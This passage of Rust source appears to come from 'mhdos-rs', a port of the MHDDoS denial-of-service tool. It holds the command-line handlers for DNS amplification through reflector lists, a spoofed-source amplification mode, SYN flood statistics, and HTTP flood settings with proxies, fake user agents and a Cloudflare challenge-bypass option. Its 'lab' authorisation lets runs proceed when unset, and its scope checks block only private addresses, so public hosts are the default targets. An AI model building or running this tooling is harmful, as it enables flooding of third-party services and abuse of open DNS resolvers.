                "l4 syn done total_sends={} bytes_out={} errors={}",
                human_count(stats.total_requests()),
                human_bytes(stats.total_bytes_out(), false),
                human_count(stats.total_errors())
            );
            Ok(())
        }
    }
}

#[cfg(feature = "amplification")]
fn parse_amp_reflectors(path: &PathBuf) -> anyhow::Result<Vec<SocketAddr>> {
    let raw = fs::read_to_string(path).with_context(|| format!("read {}", path.display()))?;
    let mut v = Vec::new();
    for line in raw.lines() {
        let s = line.trim();
        if s.is_empty() || s.starts_with('#') {
            continue;
        }
        let addr: SocketAddr = if let Ok(a) = s.parse() {
            a
        } else {
            format!("{s}:53")
                .parse()
                .with_context(|| format!("bad reflector line: {s}"))?
        };
        v.push(addr);
    }
    anyhow::ensure!(!v.is_empty(), "reflector list is empty");
    Ok(v)
}

#[cfg(feature = "amplification")]
async fn run_amp_cli(args: AmpCliArgs) -> Result<()> {
    use mhdos_rs::amplification::{require_amp_ack, run_amp_dns, AmpDnsConfig};
    require_lab_auth()?;
    require_amp_ack().map_err(|e| anyhow::anyhow!(e))?;
    match args.command {
        AmpCommands::Dns {
            reflectors,
            qname,
            workers,
            duration_secs,
            allow_private_targets,
            strict_dns_scope,
            resolved_ip_allow_cidrs,
        } => {
            enforce_flood_caps(workers, duration_secs)?;
            let list = parse_amp_reflectors(&reflectors)?;
            let mut targets = Vec::new();
            for sa in &list {
                let u = match sa.ip() {
                    IpAddr::V4(v4) => Url::parse(&format!("http://{v4}:{}/", sa.port()))
                        .with_context(|| format!("url for {sa}"))?,
                    IpAddr::V6(v6) => Url::parse(&format!("http://[{v6}]:{}/", sa.port()))
                        .with_context(|| format!("url for {sa}"))?,
                };
                targets.push(u);
            }
            let cidrs = load_cidr_allowlist(resolved_ip_allow_cidrs.as_ref())?;
            let allow_priv = allow_private_targets || lab_allow_private_env();
            enforce_target_scope(&targets, allow_priv, strict_dns_scope, &cidrs)
                .await
                .map_err(|e| anyhow::anyhow!(e))
                .context("amp dns scope")?;
            let stats = Arc::new(FloodStats::default());
            let running = Arc::new(AtomicBool::new(true));
            let r_sig = running.clone();
            tokio::spawn(async move {
                if tokio::signal::ctrl_c().await.is_ok() {
                    r_sig.store(false, Ordering::Relaxed);
                    info!("amp interrupt, stopping workers");
                }
            });
            run_amp_dns(
                AmpDnsConfig {
                    reflectors: list,
                    workers,
                    duration: Duration::from_secs(duration_secs),
                    qname,
                },
                stats.clone(),
                running,
            )
            .await
            .map_err(|e| anyhow::anyhow!(e))?;
            info!(
                "amp dns done total_sends={} bytes_out={} errors={}",
                human_count(stats.total_requests()),
                human_bytes(stats.total_bytes_out(), false),
                human_count(stats.total_errors())
            );
            Ok(())
        }
        #[cfg(all(feature = "amplification-spoof", target_os = "linux"))]
        AmpCommands::DnsSpoof {
            reflectors,
            spoof_src,
            qname,
            workers,
            duration_secs,
            allow_private_targets,
            strict_dns_scope,
            resolved_ip_allow_cidrs,
        } => {
            use mhdos_rs::amp_spoof::{require_spoof_ack, run_amp_dns_spoof, AmpDnsSpoofConfig};
            enforce_flood_caps(workers, duration_secs)?;
            require_lab_auth()?;
            require_amp_ack().map_err(|e| anyhow::anyhow!(e))?;
            require_spoof_ack().map_err(|e| anyhow::anyhow!(e))?;
            let spoof_src: std::net::Ipv4Addr = spoof_src
                .parse()
                .with_context(|| format!("--spoof-src must be IPv4, got {spoof_src}"))?;
            let list = parse_amp_reflectors(&reflectors)?;
            let mut targets = Vec::new();
            for sa in &list {
                let u = match sa.ip() {
                    IpAddr::V4(v4) => Url::parse(&format!("http://{v4}:{}/", sa.port()))
                        .with_context(|| format!("url for {sa}"))?,
                    IpAddr::V6(v6) => Url::parse(&format!("http://[{v6}]:{}/", sa.port()))
                        .with_context(|| format!("url for {sa}"))?,
                };
                targets.push(u);
            }
            let cidrs = load_cidr_allowlist(resolved_ip_allow_cidrs.as_ref())?;
            let allow_priv = allow_private_targets || lab_allow_private_env();
            enforce_target_scope(&targets, allow_priv, strict_dns_scope, &cidrs)
                .await
                .map_err(|e| anyhow::anyhow!(e))
                .context("amp dns-spoof scope")?;
            let stats = Arc::new(FloodStats::default());
            let running = Arc::new(AtomicBool::new(true));
            let r_sig = running.clone();
            tokio::spawn(async move {
                if tokio::signal::ctrl_c().await.is_ok() {
                    r_sig.store(false, Ordering::Relaxed);
                    info!("amp dns-spoof interrupt, stopping workers");
                }
            });
            run_amp_dns_spoof(
                AmpDnsSpoofConfig {
                    reflectors: list,
                    workers,
                    duration: Duration::from_secs(duration_secs),
                    qname,
                    spoof_src,
                },
                stats.clone(),
                running,
            )
            .await
            .map_err(|e| anyhow::anyhow!(e))?;
            info!(
                "amp dns-spoof done total_sends={} bytes_out={} errors={}",
                human_count(stats.total_requests()),
                human_bytes(stats.total_bytes_out(), false),
                human_count(stats.total_errors())
            );
            Ok(())
        }
    }
}

async fn resolve_ping_targets(target: &str, default_port: u16) -> anyhow::Result<Vec<SocketAddr>> {
    let t = target.trim();
    if let Ok(ip) = t.parse::<IpAddr>() {
        return Ok(vec![SocketAddr::new(ip, default_port)]);
    }
    if let Some(idx) = t.rfind(':') {
        let (h, p) = t.split_at(idx);
        let p = &p[1..];
        if let Ok(prt) = p.parse::<u16>() {
            let h = h.trim();
            let h = h.strip_prefix('[').unwrap_or(h);
            let h = h.strip_suffix(']').unwrap_or(h);
            let v: Vec<SocketAddr> = tokio::net::lookup_host((h, prt))
                .await
                .with_context(|| format!("lookup {h}:{prt}"))?
                .collect();
            if v.is_empty() {
                anyhow::bail!("no addresses for {h}:{prt}");
            }
            return Ok(v);
        }
    }
    let v: Vec<SocketAddr> = tokio::net::lookup_host((t, default_port))
        .await
        .with_context(|| format!("lookup {t}:{default_port}"))?
        .collect();
    if v.is_empty() {
        anyhow::bail!("no addresses for {t}:{default_port}");
    }
    Ok(v)
}

async fn tools_ping(target: &str, port: Option<u16>, count: u32, timeout_ms: u64) -> Result<()> {
    let to = Duration::from_millis(timeout_ms.max(1));
    let t = target.trim();
    if let Ok(u) = Url::parse(t) {
        if matches!(u.scheme(), "http" | "https") && u.host_str().is_some() {
            let client = reqwest::Client::builder()
                .timeout(to)
                .danger_accept_invalid_certs(true)
                .build()
                .context("build http client")?;
            for i in 1..=count {
                let start = Instant::now();
                match client.head(u.clone()).send().await {
                    Ok(r) => println!(
                        "probe={i} status={} time_ms={}",
                        r.status().as_u16(),
                        start.elapsed().as_millis()
                    ),
                    Err(e) => println!("probe={i} err={e}"),
                }
            }
            return Ok(());
        }
    }
    let default_port = port.unwrap_or(443);
    let addrs = resolve_ping_targets(t, default_port)
        .await
        .context("resolve ping target")?;
    let addr = *addrs.first().context("no resolved address for TCP ping")?;
    for i in 1..=count {
        let start = Instant::now();
        match timeout(to, TcpStream::connect(addr)).await {
            Ok(Ok(_)) => println!(
                "probe={i} tcp_ok addr={addr} time_ms={}",
                start.elapsed().as_millis()
            ),
            Ok(Err(e)) => println!("probe={i} tcp_err={e}"),
            Err(_) => println!("probe={i} timeout_ms={timeout_ms}"),
        }
    }
    Ok(())
}

async fn tools_check(url: &str, timeout_ms: u64, insecure_tls: bool) -> Result<()> {
    let to = Duration::from_millis(timeout_ms.max(1));
    let client = reqwest::Client::builder()
        .timeout(to)
        .danger_accept_invalid_certs(insecure_tls)
        .build()
        .context("build http client")?;
    let u = Url::parse(url).context("parse check URL")?;
    let start = Instant::now();
    match client.get(u).send().await {
        Ok(r) => println!(
            "status={} time_ms={}",
            r.status().as_u16(),
            start.elapsed().as_millis()
        ),
        Err(e) => println!("err={e} time_ms={}", start.elapsed().as_millis()),
    }
    Ok(())
}

async fn run_tools_cli(args: ToolsArgs) -> Result<()> {
    match args.command {
        ToolsCommands::Info { json, verbose } => {
            let lab_allows = lab_auth_env_allows_run();
            let allow_private = lab_allow_private_env();
            if json {
                let o = ToolsInfoJson {
                    schema_version: OUTPUT_SCHEMA_VERSION,
                    package_version: env!("CARGO_PKG_VERSION"),
                    lab_auth_env: AUTH_ENV,
                    lab_auth_allows_run: lab_allows,
                    lab_allow_private_default: allow_private,
                    l4_subcommand_enabled: cfg!(feature = "l4"),
                    raw_l4_feature: cfg!(all(feature = "raw-l4", target_os = "linux")),
                    amplification_feature: cfg!(feature = "amplification"),
                    challenge_bypass_feature: cfg!(feature = "challenge-bypass"),
                    amplification_spoof_feature: cfg!(all(
                        feature = "amplification-spoof",
                        target_os = "linux"
                    )),
                    os: std::env::consts::OS,
                    arch: std::env::consts::ARCH,
                };
                println!("{}", serde_json::to_string(&o)?);
            } else {
                println!("mhdos-rs {}", env!("CARGO_PKG_VERSION"));
                println!(
                    "{AUTH_ENV} allows_runs={} (unset=allow; set 0/false/no/off to refuse)",
                    lab_allows
                );
                println!(
                    "{ALLOW_PRIVATE_ENV} allows_private={} (unset=allow; set 0/false/no/off to block)",
                    allow_private
                );
                if verbose {
                    println!(
                        "os={} arch={}",
                        std::env::consts::OS,
                        std::env::consts::ARCH
                    );
                    println!(
                        "l4 subcommand: {}",
                        if cfg!(feature = "l4") {
                            "enabled"
                        } else {
                            "disabled (build with --no-default-features)"
                        }
                    );
                }
            }
        }
        ToolsCommands::Ping {
            target,
            port,
            count,
            timeout_ms,
        } => {
            require_lab_auth()?;
            tools_ping(&target, port, count, timeout_ms)
                .await
                .context("tools ping")?;
        }
        ToolsCommands::Cfip => {
            require_lab_auth()?;
            tools_extra::print_cloudflare_ip_ranges()
                .await
                .context("tools cfip")?;
        }
        ToolsCommands::Tssrv { domain } => {
            require_lab_auth()?;
            tools_extra::print_teamspeak_srv(&domain)
                .await
                .context("tools tssrv")?;
        }
        ToolsCommands::Dns { host, port } => {
            require_lab_auth()?;
            let mut seen = std::collections::HashSet::new();
            let rows: Vec<SocketAddr> = tokio::net::lookup_host((host.as_str(), port))
                .await
                .with_context(|| format!("lookup {host}:{port}"))?
                .collect();
            if rows.is_empty() {
                anyhow::bail!("no addresses for {host}:{port}");
            }
            for sa in rows {
                if seen.insert(sa.ip()) {
                    println!("{}", sa.ip());
                }
            }
        }
        ToolsCommands::Check {
            url,
            timeout_ms,
            insecure_tls,
        } => {
            require_lab_auth()?;
            tools_check(&url, timeout_ms, insecure_tls)
                .await
                .context("tools check")?;
        }
        ToolsCommands::Dstat {
            interval_ms,
            duration_secs,
            json,
        } => {
            run_dstat(interval_ms, duration_secs, json).await?;
        }
        ToolsCommands::ValidateScope {
            targets_file,
            strict_dns_scope,
            resolved_ip_allow_cidrs,
        } => {
            let raw = fs::read_to_string(&targets_file)
                .with_context(|| format!("read {}", targets_file.display()))?;
            let targets = parse_targets_text_with_limit(&raw, DEFAULT_MAX_TARGET_LINES)
                .map_err(|e| anyhow::anyhow!(e))
                .with_context(|| format!("parse targets file {}", targets_file.display()))?;
            let cidrs = load_cidr_allowlist(resolved_ip_allow_cidrs.as_ref())?;
            let report =
                validate_target_scope(&targets, false, strict_dns_scope, &cidrs, |host, port| {
                    Box::pin(async move {
                        tokio::net::lookup_host((host, port))
                            .await
                            .map(|rows| rows.map(|addr| addr.ip()).collect())
                            .map_err(|e| e.to_string())
                    })
                })
                .await;
            if report.passed {
                println!(
                    "scope validation PASS checked_targets={} blocked=0",
                    report.checked_targets
                );
            } else {
                println!(
                    "scope validation FAIL checked_targets={} blocked={}",
                    report.checked_targets,
                    report.blocked.len()
                );
                for blocked in &report.blocked {
                    println!("blocked: {} :: {}", blocked.target, blocked.reason);
                }
                anyhow::bail!("scope validation failed");
            }
        }
    }
    Ok(())
}

fn generate_run_id() -> String {
    let ts = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis())
        .unwrap_or(0);
    format!("run-{ts}-{:08x}", fastrand::u32(..))
}

#[derive(Clone, Debug, Default)]
struct InterfaceCounters {
    rx_bytes: u64,
    tx_bytes: u64,
    rx_packets: u64,
    tx_packets: u64,
    rx_errors: u64,
    tx_errors: u64,
    rx_drops: u64,
    tx_drops: u64,
}

#[derive(Clone, Debug)]
struct InterfaceSnapshot {
    name: String,
    counters: InterfaceCounters,
}

#[derive(Clone, Debug, Serialize)]
struct DstatInterfaceLine {
    name: String,
    rx_bytes_per_sec: u64,
    tx_bytes_per_sec: u64,
    rx_packets_per_sec: u64,
    tx_packets_per_sec: u64,
    rx_errors_per_sec: u64,
    tx_errors_per_sec: u64,
    rx_drops_per_sec: u64,
    tx_drops_per_sec: u64,
}

#[derive(Clone, Debug, Serialize)]
struct DstatSample {
    timestamp_ms: u128,
    interval_ms: u64,
    interfaces: Vec<DstatInterfaceLine>,
}

fn u64_delta(now: u64, prev: u64) -> u64 {
    now.saturating_sub(prev)
}

/// Parse `/proc/net/dev` (two header lines then `iface: rx*` / `tx*` counter columns).
fn parse_proc_net_dev(content: &str) -> Vec<InterfaceSnapshot> {
    let mut snapshots = Vec::new();
    for (line_idx, line) in content.lines().enumerate() {
        if line_idx < 2 {
            continue;
        }
        let line = line.trim_start();
        if line.is_empty() {
            continue;
        }
        let Some((iface_raw, rest)) = line.split_once(':') else {
            continue;
        };
        let name = iface_raw.trim().to_string();
        if name.is_empty() {
            continue;
        }
        let tokens: Vec<&str> = rest.split_whitespace().collect();
        if tokens.len() < 12 {
            continue;
        }
        let p = |i: usize| tokens[i].parse::<u64>().unwrap_or(0);
        let counters = InterfaceCounters {
            rx_bytes: p(0),
            rx_packets: p(1),
            rx_errors: p(2),
            rx_drops: p(3),
            tx_bytes: p(8),
            tx_packets: p(9),
            tx_errors: p(10),
            tx_drops: p(11),
        };
        snapshots.push(InterfaceSnapshot { name, counters });
    }
    snapshots
}

async fn snapshot_interfaces() -> Result<Vec<InterfaceSnapshot>> {
    let raw = tokio::fs::read_to_string("/proc/net/dev")
        .await
        .context("read /proc/net/dev")?;
    Ok(parse_proc_net_dev(&raw))
}

async fn run_dstat(interval_ms: u64, duration_secs: u64, json: bool) -> Result<()> {
    let effective_interval_ms = interval_ms.max(100);
    let mut previous = snapshot_interfaces()
        .await
        .context("collect initial interface counters")?;

    let mut ticker = interval(Duration::from_millis(effective_interval_ms));
    ticker.tick().await;
    let started = tokio::time::Instant::now();

    loop {
        ticker.tick().await;
        if duration_secs > 0 && started.elapsed() >= Duration::from_secs(duration_secs) {
            break;
        }

        let current = snapshot_interfaces()
            .await
            .context("collect interface counters")?;
        let prev_by_name: HashMap<&str, &InterfaceSnapshot> =
            previous.iter().map(|s| (s.name.as_str(), s)).collect();
        let mut lines = Vec::new();

        for now in &current {
            let Some(prev) = prev_by_name.get(now.name.as_str()) else {
                continue;
            };

            let rx_b = u64_delta(now.counters.rx_bytes, prev.counters.rx_bytes);
            let tx_b = u64_delta(now.counters.tx_bytes, prev.counters.tx_bytes);
            let rx_p = u64_delta(now.counters.rx_packets, prev.counters.rx_packets);
            let tx_p = u64_delta(now.counters.tx_packets, prev.counters.tx_packets);
            let rx_e = u64_delta(now.counters.rx_errors, prev.counters.rx_errors);
            let tx_e = u64_delta(now.counters.tx_errors, prev.counters.tx_errors);
            let rx_d = u64_delta(now.counters.rx_drops, prev.counters.rx_drops);
            let tx_d = u64_delta(now.counters.tx_drops, prev.counters.tx_drops);

            lines.push(DstatInterfaceLine {
                name: now.name.clone(),
                rx_bytes_per_sec: (rx_b * 1000) / effective_interval_ms,
                tx_bytes_per_sec: (tx_b * 1000) / effective_interval_ms,
                rx_packets_per_sec: (rx_p * 1000) / effective_interval_ms,
                tx_packets_per_sec: (tx_p * 1000) / effective_interval_ms,
                rx_errors_per_sec: (rx_e * 1000) / effective_interval_ms,
                tx_errors_per_sec: (tx_e * 1000) / effective_interval_ms,
                rx_drops_per_sec: (rx_d * 1000) / effective_interval_ms,
                tx_drops_per_sec: (tx_d * 1000) / effective_interval_ms,
            });
        }

        lines.sort_by(|a, b| a.name.cmp(&b.name));
        if json {
            let sample = DstatSample {
                timestamp_ms: started.elapsed().as_millis(),
                interval_ms: effective_interval_ms,
                interfaces: lines,
            };
            println!("{}", serde_json::to_string(&sample)?);
        } else {
            for line in &lines {
                println!(
                    "{:<24} rx:{:>10}/s tx:{:>10}/s rxp:{:>8}/s txp:{:>8}/s rxe:{:>6}/s txe:{:>6}/s rxd:{:>6}/s txd:{:>6}/s",
                    line.name,
                    human_bytes(line.rx_bytes_per_sec, false),
                    human_bytes(line.tx_bytes_per_sec, false),
                    human_count(line.rx_packets_per_sec),
                    human_count(line.tx_packets_per_sec),
                    human_count(line.rx_errors_per_sec),
                    human_count(line.tx_errors_per_sec),
                    human_count(line.rx_drops_per_sec),
                    human_count(line.tx_drops_per_sec),
                );
            }
            if !lines.is_empty() {
                println!();
            }
        }

        previous = current;
    }

    Ok(())
}

fn load_runtime_config(path: &std::path::Path) -> Result<RuntimeConfigFile> {
    let raw = fs::read_to_string(path).with_context(|| format!("read {}", path.display()))?;
    let cfg: RuntimeConfigFile =
        toml::from_str(&raw).with_context(|| format!("parse TOML {}", path.display()))?;
    Ok(cfg)
}

fn merge_l7_config(cli: L7CliArgs, file_cfg: L7RuntimeConfig) -> Result<EffectiveL7Config> {
    let mut merged = EffectiveL7Config::default();
    let c = cli.core;
    let a = cli.advanced;

    merged.name = file_cfg.name;
    merged.url = c.url.or(file_cfg.url);
    merged.targets_file = c.targets_file.or(file_cfg.targets_file);
    merged.method = c.method.or(file_cfg.method).unwrap_or(merged.method);
    merged.workers = c.workers.or(file_cfg.workers).unwrap_or(merged.workers);
    merged.duration_secs = c
        .duration_secs
        .or(file_cfg.duration_secs)
        .unwrap_or(merged.duration_secs);
    merged.rpc = c.rpc.or(file_cfg.rpc).unwrap_or(merged.rpc);
    merged.rps_cap = c.rps_cap.or(file_cfg.rps_cap);
    merged.insecure_tls = a
        .insecure_tls
        .or(file_cfg.insecure_tls)
        .unwrap_or(merged.insecure_tls);
    merged.allow_slow_https = a
        .allow_slow_https
        .or(file_cfg.allow_slow_https)
        .unwrap_or(merged.allow_slow_https);
    merged.proxy_file = a.proxy_file.or(file_cfg.proxy_file);
    merged.proxy_config = a.proxy_config.or(file_cfg.proxy_config);
    merged.useragents_file = a.useragents_file.or(file_cfg.useragents_file);
    merged.referers_file = a.referers_file.or(file_cfg.referers_file);
    merged.allowlist = c.allowlist.or(file_cfg.allowlist);
    merged.allow_private_targets = if c.allow_private_targets {
        true
    } else {
        file_cfg.allow_private_targets.unwrap_or(false)
    };
    merged.strict_dns_scope = if c.strict_dns_scope {
        true
    } else {
        file_cfg.strict_dns_scope.unwrap_or(false)
    };
    merged.resolved_ip_allow_cidrs = a
        .resolved_ip_allow_cidrs
        .or(file_cfg.resolved_ip_allow_cidrs);
    merged.max_target_lines = a
        .max_target_lines
        .or(file_cfg.max_target_lines)
        .unwrap_or(DEFAULT_MAX_TARGET_LINES);
    merged.audit_log = a.audit_log.or(file_cfg.audit_log);
    merged.audit_max_bytes = a
        .audit_max_bytes
        .or(file_cfg.audit_max_bytes)
        .unwrap_or(DEFAULT_AUDIT_MAX_BYTES);
    merged.mtls_cert = a.mtls_cert.or(file_cfg.mtls_cert);
    merged.mtls_key = a.mtls_key.or(file_cfg.mtls_key);
    merged.no_preflight = if c.no_preflight {
        true
    } else {
        file_cfg.no_preflight.unwrap_or(false)
    };
    merged.summary_json = if c.summary_json {
        true
    } else {
        file_cfg.summary_json.unwrap_or(false)
    };
    merged.summary_prometheus = if c.summary_prometheus {
        true
    } else {
        file_cfg.summary_prometheus.unwrap_or(false)
    };
    merged.interval_json = if c.interval_json {
        true
    } else {
        file_cfg.interval_json.unwrap_or(false)
    };
    merged.upload_body_bytes = a.upload_body_bytes.or(file_cfg.upload_body_bytes);
    merged.killer_fanout = a
        .killer_fanout
        .or(file_cfg.killer_fanout)
        .unwrap_or(merged.killer_fanout)
        .clamp(1, 256);
    merged.bombardier_path = a
        .bombardier_path
        .or(file_cfg.bombardier_path)
        .unwrap_or(merged.bombardier_path);
    merged.cfb_helper = a.cfb_helper.or(file_cfg.cfb_helper);

    if merged.url.is_none() && merged.targets_file.is_none() {
        anyhow::bail!(
            "missing targets: set --url, --targets-file, or l7.url/l7.targets_file in config"
        );
    }

    Ok(merged)
}

fn enforce_safety_guards(merged: &EffectiveL7Config) -> std::result::Result<(), MhdosError> {
    if !lab_auth_env_allows_run() {
        return Err(MhdosError::UnauthorizedRun);
    }
    if merged.workers > DEFAULT_MAX_CONCURRENCY {
        return Err(MhdosError::WorkersCapExceeded {
            got: merged.workers,
            max: DEFAULT_MAX_CONCURRENCY,
        });
    }
    if merged.duration_secs > DEFAULT_MAX_DURATION_SECS {
        return Err(MhdosError::DurationCapExceeded {
            got: merged.duration_secs,
            max: DEFAULT_MAX_DURATION_SECS,
        });
    }
    if merged.mtls_cert.is_some() ^ merged.mtls_key.is_some() {
        return Err(MhdosError::MtlsConfig(
            "both --mtls-cert and --mtls-key are required".to_string(),
        ));
    }
    if let Some(n) = merged.upload_body_bytes {
        if n == 0 {
            return Err(MhdosError::UploadBodyConfig(
                "upload_body_bytes must be >= 1 when set".to_string(),
            ));
        }
        if n > MAX_UPLOAD_BODY_BYTES {
            return Err(MhdosError::UploadBodyConfig(format!(
                "upload_body_bytes {n} exceeds max {MAX_UPLOAD_BODY_BYTES}"
            )));
        }
    }
    Ok(())
}

fn allow_private_targets_enabled(merged: &EffectiveL7Config) -> bool {
    merged.allow_private_targets || lab_allow_private_env()
}

fn is_private_or_reserved_ip(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(v4) => {
            v4.is_private()
                || v4.is_loopback()
                || v4.is_link_local()
                || v4.is_broadcast()
                || v4.is_multicast()
                || v4.is_unspecified()
                || v4.is_documentation()
        }
        IpAddr::V6(v6) => {
            v6.is_loopback()
                || v6.is_multicast()
                || v6.is_unspecified()
                || v6.is_unique_local()
                || v6.is_unicast_link_local()
        }
    }
}

fn load_cidr_allowlist(path: Option<&PathBuf>) -> Result<Vec<IpNet>> {
    let Some(path) = path else {
        return Ok(Vec::new());
    };
    let text = fs::read_to_string(path).with_context(|| format!("read {}", path.display()))?;
    let mut nets = Vec::new();
    for line in text.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let net = trimmed
            .parse::<IpNet>()
            .map_err(|e| anyhow::anyhow!(MhdosError::CidrParse(e.to_string())))?;
        nets.push(net);
    }
    Ok(nets)
}

fn ip_allowed_by_cidrs(ip: IpAddr, cidrs: &[IpNet]) -> bool {
    cidrs.iter().any(|net| net.contains(&ip))
}

fn map_block_reason_to_error(
    blocked_target: &str,
    reason: &ScopeBlockReason,
) -> std::result::Result<(), MhdosError> {
    match reason {
        ScopeBlockReason::DnsResolutionFailed(host)
        | ScopeBlockReason::NoResolvedAddresses(host) => {
            Err(MhdosError::DnsResolutionFailed(host.clone()))
        }
        _ => Err(MhdosError::PrivateTargetBlocked(blocked_target.to_string())),
    }
}

async fn validate_target_scope<R>(
    targets: &[Url],
    allow_private: bool,
    strict_dns_scope: bool,
    cidr_allowlist: &[IpNet],
    resolver: R,
) -> ScopeValidationReport
where
    R: for<'a> Fn(&'a str, u16) -> ResolveFuture<'a>,
{
    let blocked = collect_scope_blocks(
        targets,
        allow_private,
        strict_dns_scope,
        cidr_allowlist,
        resolver,
    )
    .await;
    ScopeValidationReport {
        passed: blocked.is_empty(),
        checked_targets: targets.len(),
        blocked: blocked
            .into_iter()
            .map(|(target, reason)| ScopeBlockedTarget {
                target,
                reason: reason.message(),
            })
            .collect(),
    }
}

async fn collect_scope_blocks<R>(
    targets: &[Url],
    allow_private: bool,
    strict_dns_scope: bool,
    cidr_allowlist: &[IpNet],
    resolver: R,
) -> Vec<(String, ScopeBlockReason)>
where
    R: for<'a> Fn(&'a str, u16) -> ResolveFuture<'a>,
{
    if allow_private {
        return Vec::new();
    }

    let mut dns_cache: HashMap<String, Option<ScopeBlockReason>> = HashMap::new();
    let mut blocked: Vec<(String, ScopeBlockReason)> = Vec::new();

    for t in targets {
        let Some(host) = t.host_str() else {
            continue;
        };
        let lower = host.to_ascii_lowercase();
        let block_reason = if lower == "localhost" || lower.ends_with(".localhost") {
            Some(ScopeBlockReason::LocalhostHost)
        } else if let Ok(ip) = host.parse::<IpAddr>() {
            if is_private_or_reserved_ip(ip) && !ip_allowed_by_cidrs(ip, cidr_allowlist) {
                Some(ScopeBlockReason::PrivateLiteral(ip))
            } else {
                None
            }
        } else if let Some(cached) = dns_cache.get(&lower) {
            cached.clone()
        } else {
            let port = t.port_or_known_default().unwrap_or(80);
            let computed = match resolver(host, port).await {
                Ok(ips) => {
                    if ips.is_empty() && strict_dns_scope {
                        Some(ScopeBlockReason::NoResolvedAddresses(host.to_string()))
                    } else {
                        ips.into_iter()
                            .find(|ip| {
                                is_private_or_reserved_ip(*ip)
                                    && !ip_allowed_by_cidrs(*ip, cidr_allowlist)
                            })
                            .map(ScopeBlockReason::PrivateResolved)
                    }
                }
                Err(_) if strict_dns_scope => {
                    Some(ScopeBlockReason::DnsResolutionFailed(host.to_string()))
                }
                Err(_) => None,
            };
            dns_cache.insert(lower.clone(), computed.clone());
            computed
        };

        if let Some(reason) = block_reason {
            blocked.push((t.to_string(), reason));
        }
    }
    blocked
}

async fn enforce_target_scope(
    targets: &[Url],
    allow_private: bool,
    strict_dns_scope: bool,
    cidr_allowlist: &[IpNet],
) -> std::result::Result<(), MhdosError> {
    let blocked = collect_scope_blocks(
        targets,
        allow_private,
        strict_dns_scope,
        cidr_allowlist,
        |host, port| {
            Box::pin(async move {
                tokio::net::lookup_host((host, port))
                    .await
                    .map(|rows| rows.map(|addr| addr.ip()).collect())
                    .map_err(|e| e.to_string())
            })
        },
    )
    .await;
    if let Some((target, reason)) = blocked.first() {
        return map_block_reason_to_error(target, reason);
    }
    Ok(())
}

fn append_audit_log(path: &PathBuf, effective: &EffectiveL7Config) -> Result<()> {
    if let Ok(meta) = fs::metadata(path) {
        if meta.len() >= effective.audit_max_bytes {
            let rotated = PathBuf::from(format!("{}.1", path.display()));
            if rotated.exists() {
                fs::remove_file(&rotated)
                    .with_context(|| format!("remove {}", rotated.display()))?;
            }
            fs::rename(path, &rotated).with_context(|| {
                format!(
                    "rotate audit log {} -> {}",
                    path.display(),
                    rotated.display()
                )
            })?;
        }
    }
    let argv: Vec<String> = std::env::args().collect();
    let ts = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_err(|e| anyhow::anyhow!(MhdosError::AuditLog(e.to_string())))?
        .as_millis();
    let event = AuditEvent {
        schema_version: OUTPUT_SCHEMA_VERSION,
        run_id: &effective.run_id,
        scenario_id: effective.scenario_id.as_deref(),
        timestamp_unix_ms: ts,
        argv: &argv,
        effective,
    };
    let line = serde_json::to_string(&event)
        .map_err(|e| anyhow::anyhow!(MhdosError::AuditLog(e.to_string())))?;
    let mut f = OpenOptions::new()
        .create(true)
        .append(true)
        .open(path)
        .with_context(|| format!("open audit log {}", path.display()))?;
    writeln!(f, "{line}").with_context(|| format!("append audit log {}", path.display()))?;
    Ok(())
}

fn effective_from_runtime(cfg: L7RuntimeConfig) -> Result<EffectiveL7Config> {
    let mut out = EffectiveL7Config::default();
    out.name = cfg.name;
    out.url = cfg.url;
    out.targets_file = cfg.targets_file;
    out.method = cfg.method.unwrap_or(out.method);
    out.workers = cfg.workers.unwrap_or(out.workers);
    out.duration_secs = cfg.duration_secs.unwrap_or(out.duration_secs);
    out.rpc = cfg.rpc.unwrap_or(out.rpc);
    out.rps_cap = cfg.rps_cap;
    out.insecure_tls = cfg.insecure_tls.unwrap_or(out.insecure_tls);
    out.allow_slow_https = cfg.allow_slow_https.unwrap_or(out.allow_slow_https);
    out.proxy_file = cfg.proxy_file;
    out.proxy_config = cfg.proxy_config;
    out.useragents_file = cfg.useragents_file;
    out.referers_file = cfg.referers_file;
    out.allowlist = cfg.allowlist;
    out.allow_private_targets = cfg.allow_private_targets.unwrap_or(false);
    out.strict_dns_scope = cfg.strict_dns_scope.unwrap_or(false);
    out.resolved_ip_allow_cidrs = cfg.resolved_ip_allow_cidrs;
    out.max_target_lines = cfg.max_target_lines.unwrap_or(DEFAULT_MAX_TARGET_LINES);
    out.audit_log = cfg.audit_log;
    out.audit_max_bytes = cfg.audit_max_bytes.unwrap_or(DEFAULT_AUDIT_MAX_BYTES);
    out.mtls_cert = cfg.mtls_cert;
    out.mtls_key = cfg.mtls_key;
    out.no_preflight = cfg.no_preflight.unwrap_or(false);
    out.summary_json = cfg.summary_json.unwrap_or(false);
    out.summary_prometheus = cfg.summary_prometheus.unwrap_or(false);
    out.interval_json = cfg.interval_json.unwrap_or(false);
    out.upload_body_bytes = cfg.upload_body_bytes.or(out.upload_body_bytes);
    out.killer_fanout = cfg.killer_fanout.unwrap_or(out.killer_fanout).clamp(1, 256);
    out.bombardier_path = cfg
        .bombardier_path
        .clone()
        .unwrap_or_else(|| out.bombardier_path.clone());
    out.cfb_helper = cfg.cfb_helper.or(out.cfb_helper);
    if out.url.is_none() && out.targets_file.is_none() {
        anyhow::bail!("scenario missing targets: set url or targets_file");
    }
    Ok(out)
}

async fn run_job_cli(args: JobArgs) -> Result<()> {
    let runtime = load_runtime_config(&args.file)
        .with_context(|| format!("load job file {}", args.file.display()))?;
    if runtime.scenario.is_empty() {
        anyhow::bail!("job file must contain at least one [[scenario]] entry");
    }
    for (idx, scenario) in runtime.scenario.into_iter().enumerate() {
        let mut merged = effective_from_runtime(scenario)?;
        merged.run_id = generate_run_id();
        if merged.scenario_id.is_none() {
            merged.scenario_id = merged
                .name
                .clone()
                .or_else(|| Some(format!("scenario-{}", idx + 1)));
        }
        let summary = execute_l7_run(&merged).await?;
        if merged.summary_json {
            println!("{}", serde_json::to_string(&summary)?);
        }
        if merged.summary_prometheus {
            print!("{}", format_run_summary_prometheus(&summary));
        }
    }
    Ok(())
}

